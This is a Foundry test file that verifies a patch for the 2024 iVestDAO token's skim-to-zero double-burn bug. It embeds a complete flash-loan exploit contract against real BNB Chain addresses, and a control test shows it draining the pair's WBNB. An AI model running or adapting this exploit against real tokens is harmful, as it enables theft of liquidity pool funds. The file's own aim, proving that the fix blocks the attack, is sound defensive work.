// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the iVestDAO (Aug 2024) skim(address(0)) double burn.
//
// The fix (patch/fix.diff): iVESTDAO._transfer() returns right after the burn donation
// `__MakeDonation(from, amount, 3)` when `to == address(0)`, instead of falling through
// into `_tokenTransfer(from, to, amount, takeFee)` and debiting the sender a second time.
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2024-08-IvestDao_exp --match-path test/IvestDao_patch.sol -vv

interface IWBNBLike {
    function balanceOf(address) external view returns (uint256);
    function approve(address guy, uint256 wad) external returns (bool);
    function transfer(address dst, uint256 wad) external returns (bool);
    function deposit() external payable;
}

interface IIvest {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function approve(address spender, uint256 amount) external returns (bool);
    function transfer(address to, uint256 amount) external returns (bool);
}

interface IPairV2 {
    function skim(address to) external;
    function sync() external;
    function getReserves() external view returns (uint112, uint112, uint32);
}

interface IPoolV3 {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

interface IRouterV2 {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

IWBNBLike constant WBNB = IWBNBLike(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IIvest constant IVEST = IIvest(0x786fCF76dC44B29845f284B81f5680b6c47302c6);
IPoolV3 constant POOL = IPoolV3(0x36696169C63e42cd08ce11f5deeBbCeBae652050);
IRouterV2 constant ROUTER = IRouterV2(0x10ED43C718714eb63d5aA57B78B54704E256024E);
IPairV2 constant PAIR = IPairV2(0x2607118D363789f841d952f02e359BFa483955f9);

function swapTokens(address a, address b, uint256 amount, address to) {
    IIvest(a).approve(address(ROUTER), amount);
    address[] memory path = new address[](2);
    path[0] = a;
    path[1] = b;
    ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, to, block.timestamp);
}

/// The DeFiHackLabs attack from test/IvestDao_exp.sol (the inline flash callback), moved into
/// its own contract so it can run against both versions. Calls and constants are unchanged.
contract IvestAttacker {
    uint256 internal borrowAmount;

    function run() external {
        borrowAmount = 1200 ether;
        POOL.flash(address(this), 0, borrowAmount, "");
    }

    function pancakeV3FlashCallback(uint256, uint256 fee1, bytes memory) external {
        for (uint256 i = 0; i < 30; i++) {
            swapTokens(address(WBNB), address(IVEST), 40 ether, address(this));
        }
        for (uint256 i = 0; i < 3; i++) {
            IVEST.transfer(address(PAIR), 100_000_000_000);
            PAIR.skim(address(0));
            PAIR.sync();
        }
        IVEST.transfer(address(PAIR), 13_520_128_050);
        PAIR.skim(address(0));
        PAIR.sync();
        swapTokens(address(IVEST), address(WBNB), 30_820_994_590, address(this));
        WBNB.transfer(address(POOL), borrowAmount + fee1);
    }
}

contract IvestDaoPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x786fcf76dc44b29845f284b81f5680b6c47302c6.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 41_289_497);
        vm.label(address(IVEST), "iVESTDAO");
        vm.label(address(PAIR), "iVest/WBNB pair");
    }

    function _applyPatch() internal {
        vm.etch(address(IVEST), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (IvestAttacker) {
        return new IvestAttacker{salt: bytes32(uint256(0x1fe57))}();
    }

    /// Control: the unpatched token lets the attack drain the pair's WBNB side.
    function test_vulnerable_exploitDrainsPair() public {
        uint256 pairWbnbBefore = WBNB.balanceOf(address(PAIR));
        IvestAttacker attacker = _newAttacker();
        attacker.run();
        uint256 profit = WBNB.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker WBNB profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB before", pairWbnbBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB after", WBNB.balanceOf(address(PAIR)), 18);
        assertGt(profit, 300 ether, "vulnerable token: attacker drains the pair");
    }

    /// The patched token: the same attack cannot repay its flash loan and reverts; the pair keeps its WBNB.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairWbnbBefore = WBNB.balanceOf(address(PAIR));
        (uint112 r0Before, uint112 r1Before,) = PAIR.getReserves();
        IvestAttacker attacker = _newAttacker();

        vm.expectRevert(bytes(""));
        attacker.run();

        (uint112 r0After, uint112 r1After,) = PAIR.getReserves();
        emit log_named_decimal_uint("patched: pair WBNB before", pairWbnbBefore, 18);
        emit log_named_decimal_uint("patched: pair WBNB after", WBNB.balanceOf(address(PAIR)), 18);
        emit log_named_decimal_uint("patched: attacker WBNB", WBNB.balanceOf(address(attacker)), 18);
        assertEq(WBNB.balanceOf(address(attacker)), 0, "attacker gains nothing");
        assertEq(WBNB.balanceOf(address(PAIR)), pairWbnbBefore, "pair keeps its WBNB");
        assertEq(r0After, r0Before, "iVest reserve unchanged");
        assertEq(r1After, r1Before, "WBNB reserve unchanged");
    }

    /// The mechanism, step by step on the patched token: skim(address(0)) burns only the
    /// surplus once, so sync() finds balance == reserve and the iVest reserve does not drop.
    function test_patched_skimToZeroBurnsSurplusOnce() public {
        _applyPatch();
        address user = makeAddr("user");
        vm.deal(user, 10 ether);
        vm.startPrank(user);
        WBNB.deposit{value: 10 ether}();
        swapTokens(address(WBNB), address(IVEST), 10 ether, user);

        (uint112 r0Before,,) = PAIR.getReserves();
        uint256 supplyBefore = IVEST.totalSupply();
        IVEST.transfer(address(PAIR), 1_000_000_000); // 100,000 iVest surplus (less transfer fees)
        uint256 surplus = IVEST.balanceOf(address(PAIR)) - r0Before;
        uint256 supplyAfterSend = IVEST.totalSupply();
        PAIR.skim(address(0));
        PAIR.sync();
        vm.stopPrank();

        (uint112 r0After,,) = PAIR.getReserves();
        emit log_named_uint("patched: surplus skimmed to address(0)", surplus);
        emit log_named_uint("patched: iVest reserve before", r0Before);
        emit log_named_uint("patched: iVest reserve after skim+sync", r0After);
        emit log_named_uint("patched: supply burned by skim", supplyAfterSend - IVEST.totalSupply());
        assertApproxEqAbs(r0After, r0Before, 2, "skim(0)+sync leaves the iVest reserve in place");
        assertEq(supplyAfterSend - IVEST.totalSupply(), surplus, "exactly the surplus is burned");
        assertLt(IVEST.totalSupply(), supplyBefore, "burn donations still burn");
    }

    /// The patch keeps burn donations working for an ordinary holder: sending X to address(0)
    /// lowers the sender's balance and the total supply by X (once), and normal transfers still work.
    function test_patched_burnDonationDebitsOnce() public {
        _applyPatch();
        address user = makeAddr("user");
        address friend = makeAddr("friend");
        vm.deal(user, 10 ether);
        vm.startPrank(user);
        WBNB.deposit{value: 10 ether}();
        swapTokens(address(WBNB), address(IVEST), 10 ether, user);

        uint256 balBefore = IVEST.balanceOf(user);
        uint256 supplyBefore = IVEST.totalSupply();
        uint256 burnAmount = 500_000_000; // 50,000 iVest
        IVEST.transfer(address(0), burnAmount);
        emit log_named_uint("patched: user balance before burn", balBefore);
        emit log_named_uint("patched: user balance after burn", IVEST.balanceOf(user));
        assertApproxEqAbs(balBefore - IVEST.balanceOf(user), burnAmount, 1, "sender debited once");
        assertEq(supplyBefore - IVEST.totalSupply(), burnAmount, "supply drops by the burned amount");

        uint256 friendBefore = IVEST.balanceOf(friend);
        IVEST.transfer(friend, 100_000_000);
        vm.stopPrank();
        assertGt(IVEST.balanceOf(friend), friendBefore, "ordinary transfers still work");
    }
}
